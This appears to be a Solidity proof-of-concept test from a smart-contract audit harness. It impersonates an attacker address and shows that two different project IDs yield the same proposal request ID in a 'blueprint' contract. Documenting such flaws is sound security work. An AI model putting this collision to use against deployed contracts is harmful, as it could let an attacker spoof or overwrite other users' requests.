// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 p1 = keccak256(abi.encodePacked("project-one"));
        bytes32 p2 = keccak256(abi.encodePacked("project-two"));

        vm.startPrank(attacker);
        bytes32 r1 = blueprint.createProjectIDAndProposalRequest(p1, "", "");
        bytes32 r2 = blueprint.createProjectIDAndProposalRequest(p2, "", "");
        vm.stopPrank();

        assertEq(r1, r2, "requestID collision expected");
    }
}
